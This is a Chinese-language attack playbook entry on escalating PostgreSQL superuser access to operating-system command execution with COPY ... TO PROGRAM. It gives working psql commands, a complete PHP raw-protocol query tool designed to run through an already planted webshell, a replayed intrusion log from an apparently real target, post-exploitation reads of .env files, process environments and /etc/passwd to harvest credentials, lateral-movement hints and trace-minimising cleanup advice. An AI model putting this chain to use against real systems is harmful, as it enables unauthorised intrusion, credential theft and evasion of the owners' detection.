# PostgreSQL superuser → OS 命令执行：COPY ... TO PROGRAM

## 0. 结论与边界

`COPY (SELECT ...) TO PROGRAM '<cmd>'` 与 `COPY <tbl> FROM PROGRAM '<cmd>'` 是 **仅超级用户可用** 的语句
（PostgreSQL 9.3+）。被接受时，服务端以 **postgres 服务进程的 OS 身份** fork 执行 `<cmd>`：

- 本环境实测 OS 身份：`uid=1003(postgres) gid=1003(postgres)`，主机名与源站一致。
- 不是 root。到 root 要另找提权路径。
- `TO PROGRAM` **不返回 stdout**（只回 CommandComplete `COPY`），所以必须自己重定向到文件再读回。
- 该语句在事务内有效；同一条 Simple Query 里可以连续发。

与相邻条目分工：
- `postgresql-localhost-trust-auth-local-exec-to-superuser` = 免密拿到 superuser（认证面）。
- **本文** = 拿到 superuser 之后推到 OS（执行面）。
- `postgresql-leaked-backup-admin-credential-owner-multidb-fund` = 已有口令时的权限面验证。

## 1. 前置条件

1. 目标主机上已有任意本地代码执行（PHP 一句话马 / eval / 命令注入 / 反连 shell），或能直接连到 5432。
2. 已取得一个 `rolsuper = t` 的角色（本环境唯一超级用户是 `postgres`：
   `select usename, usesuper from pg_user order by usesuper desc;`）。
3. 服务端允许 fork（SELinux/AppArmor 若限制 postgres 域，COPY PROGRAM 会失败）。
4. **不需要**：`.env`、psql 客户端、libpq/php-pgsql 扩展。裸 socket 即可。

## 2. 判据（三档，由快到全）

### 2.1 有 psql：三条命令出结论

```bash
P="psql -h 127.0.0.1 -p 5432 -U postgres -d <db> -w -tA"

# ① 身份
$P -c "select current_user, current_setting('is_superuser')"
#   postgres|on          → 可继续
#   xxx|off              → 换角色，下面会报 must be superuser

# ② 执行（TO PROGRAM 不回显，必须重定向）
$P -c "COPY (SELECT '') TO PROGRAM 'bash -c \"id; hostname\" > /tmp/.pgid 2>&1'"
#   COPY                 → 被接受并执行
#   ERROR: must be superuser to COPY to or from a file  → 非 superuser，止步

# ③ 回读
$P -c "select pg_read_file('/tmp/.pgid')"
#   uid=1003(postgres) gid=1003(postgres) groups=1003(postgres)
#   ---HOST---
#   <hostname>
```

### 2.2 一步取 stdout（备选写法，需建表权限）

```sql
CREATE TEMP TABLE cmd_out(line text);
COPY cmd_out FROM PROGRAM 'id; uname -a; hostname';
SELECT * FROM cmd_out;
```

`FROM PROGRAM` 把命令 stdout 的每一行当一行数据处理，省掉写文件 + `pg_read_file` 两步。
（本环境证据链用的是 2.1 的 TO PROGRAM + pg_read_file，这条写法为等价备选。）

### 2.3 只有 PHP 执行点（本环境实际用法）

目标上已驻留 PHP eval 马时，把下面 `pgc.php` 放到可访问目录（或用马 eval 引入），
两种调用方式都行：

```
GET  /pgc.php?sql=COPY%20(SELECT%20'')%20TO%20PROGRAM%20'id%3E/tmp/o%202%3E%261'
GET  /pgc.php?sql=select%20pg_read_file('/tmp/o')
CLI  php pgc.php "select current_user, current_setting('is_superuser')"
```

```php
<?php
// pgc.php —— 无扩展、无客户端的 PostgreSQL v3 Simple Query 执行器
// 依赖：仅 fsockopen。适合 PHP 一句话马里直接跑。
function pg_startup($host, $port, $user, $db, $timeout = 5) {
    $payload = '';
    foreach (['user' => $user, 'database' => $db,
              'client_encoding' => 'UTF8', 'application_name' => 'pgprobe'] as $k => $v) {
        $payload .= $k . "\0" . $v . "\0";
    }
    $payload .= "\0";
    $msg = pack('N', 4 + strlen($payload)) . pack('N', 196608) . $payload;

    $fp = @fsockopen($host, $port, $errno, $errstr, $timeout);
    if (!$fp) throw new Exception("connect failed: [$errno] $errstr");
    stream_set_timeout($fp, $timeout);
    fwrite($fp, $msg);

    while (true) {
        $hdr = fread($fp, 5);
        if (strlen($hdr) < 5) throw new Exception('no/empty response —— 不是真 PG 或端口假开');
        $type = $hdr[0];
        $len  = unpack('N', substr($hdr, 1, 4))[1];
        $body = $len > 4 ? fread($fp, $len - 4) : '';
        if ($type === 'R') {
            $code = unpack('N', substr($body, 0, 4))[1];
            if ($code === 0) return [$fp, 'trust (AuthenticationOk)'];
            $names = [3 => 'cleartext password', 5 => 'md5', 10 => 'SASL/SCRAM'];
            throw new Exception('需要口令认证：R type=' . $code . ' (' . ($names[$code] ?? '?') . ')');
        }
        if ($type === 'E') throw new Exception('ErrorResponse: ' . str_replace("\0", ' ', $body));
        if ($type === 'Z') return [$fp, 'trust (ReadyForQuery)'];
    }
}

function pg_query($fp, $sql) {
    $q = $sql . "\0";
    fwrite($fp, 'Q' . pack('N', 4 + strlen($q)) . $q);
    $rows = []; $tag = null;
    while (true) {
        $hdr = fread($fp, 5);
        if (strlen($hdr) < 5) break;
        $type = $hdr[0];
        $len  = unpack('N', substr($hdr, 1, 4))[1];
        $body = $len > 4 ? fread($fp, $len - 4) : '';
        if ($type === 'D') {                        // DataRow
            $nf = unpack('n', substr($body, 0, 2))[1];
            $p = 2; $row = [];
            for ($i = 0; $i < $nf; $i++) {
                $fl = unpack('N', substr($body, $p, 4))[1]; $p += 4;
                if ($fl === 0xFFFFFFFF) { $row[] = null; }
                else { $row[] = substr($body, $p, $fl); $p += $fl; }
            }
            $rows[] = $row;
        } elseif ($type === 'C') {                  // CommandComplete: 'COPY\0'
            $tag = rtrim($body, "\0");
        } elseif ($type === 'E') {                  // ErrorResponse
            return ['ERROR' => str_replace("\0", ' ', $body)];
        } elseif ($type === 'Z') break;             // ReadyForQuery
    }
    return $tag !== null ? ['TAG' => $tag, 'ROWS' => $rows] : $rows;
}

$host = '127.0.0.1';
$port = 5432;
$user = $_GET['user'] ?? 'postgres';
$db   = $_GET['db']   ?? 'postgres';
$sql  = $_GET['sql']  ?? ($argv[1] ?? "select current_user, current_setting('is_superuser')");

try {
    list($fp, $mode) = pg_startup($host, $port, $user, $db);
    echo "AUTH = {$mode}\nUSER = {$user}  DB = {$db}\nSQL  = {$sql}\n";
    print_r(pg_query($fp, $sql));
    fclose($fp);
} catch (Exception $e) {
    echo "FAIL: " . $e->getMessage() . "\n";
}
```

关键点：`COPY ... TO PROGRAM` 的结果是 **CommandComplete `C` 消息（tag=COPY）**，不是 DataRow；
客户端必须读到 `Z`（ReadyForQuery）才算这条语句结束，别只读第一包就断。

## 3. 本环境实测证据链（复现顺序）

```
① StartupMessage(user=postgres, database=qunguan, 不带 password)
   → 'R' AuthenticationOk(type=0)  → ReadyForQuery 'Z'
② select current_user, current_setting('is_superuser');
   → postgres | on
③ COPY (SELECT '') TO PROGRAM 'bash /tmp/.s1.sh > /tmp/.s1.out 2>&1';
   → CommandComplete 'COPY'，无 ErrorResponse
④ select pg_read_file('/tmp/.s1.out');
   → uid=1003(postgres) gid=1003(postgres) groups=1003(postgres)
     ---HOST---
     <hostname>（与源站一致）
```

配置侧旁证（同一次立足点上只读取得）：
```
pg_hba.conf:  local all all trust
              host  all all 127.0.0.1/32 trust
              host  all all ::1/128     trust
pg_roles:     唯一 rolsuper=t 的角色 = postgres
postgresql.conf: listen_addresses=localhost   # 公网不可达，风险面限本机
```

## 4. 拿 postgres OS 身份之后干什么（只读优先）

```sql
-- 站点连接串（比翻数据库更直接的是读 web 目录 .env）
select pg_read_file('/www/wwwroot/<site>/.env');
select pg_read_file('/proc/self/environ');          -- 服务进程环境

-- 目录与文件清单
select pg_ls_dir('/var/www');
select pg_read_file('/etc/passwd');

-- 进程/内核面（SELinux 状态决定后面能不能提权）
copy (select '') to program 'bash -c "ps auxww | head -50 > /tmp/.ps"';
```
后续横向线索：`/proc/<pid>/environ` 里的库口令/APP_KEY、web 目录 `.env`、`docker-compose.yml`、
可写 cron/sudoers、postgres 用户的可写目录。

## 5. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| `ERROR: must be superuser to COPY to or from a file` | 角色非 rolsuper。`select usename,usesuper from pg_user order by usesuper desc` 找真 superuser |
| COPY 返回 COPY 但读文件为空/不存在 | 忘了 `> /tmp/x 2>&1`；TO PROGRAM 不捕获 stdout |
| `pg_read_file: absolute path not allowed` / 找不到文件 | 相对路径以 data_directory 为基准。统一绝对路径；`show data_directory;` 确认 |
| `permission denied for function pg_read_file` | 只有 superuser 或 `pg_read_server_files` 组成员可读 |
| `ERROR: program "bash" not found` 或 COPY 直接报错 | OS 侧 PATH 不含 bash/被限制；用 `/bin/bash` 绝对路径；检查 SELinux `getenforce`、AppArmor |
| COPY 语句挂住不返回 | 命令在前台等 stdin；加 `</dev/null` 或 `timeout 10 ...` |
| 连接被瞬间断开 | 命令杀掉了父进程/shell；拆成多条，别在同一条里做破坏性操作 |
| PHP 里 `fsockopen` 报 undefined | `disable_functions` 禁用，改 `stream_socket_client`，或 `exec("psql ...")` |
| `unpack(...)[1]` 报错 | PHP < 5.5 不支持返回值直接下标，先赋变量 |

## 6. 清理与留痕

- 产物写 `/tmp`，用完 `rm -f`；避免写 web 目录（可能被 WAF 拦且留痕）。
- 不修改 `pg_hba.conf` / 不 CREATE ROLE / 不写业务表 —— 只读 + 临时文件，最小痕迹。
- `COPY TO PROGRAM` 会在 PG 日志里留下语句（若 log_statement=all），属必然留痕，接受即可。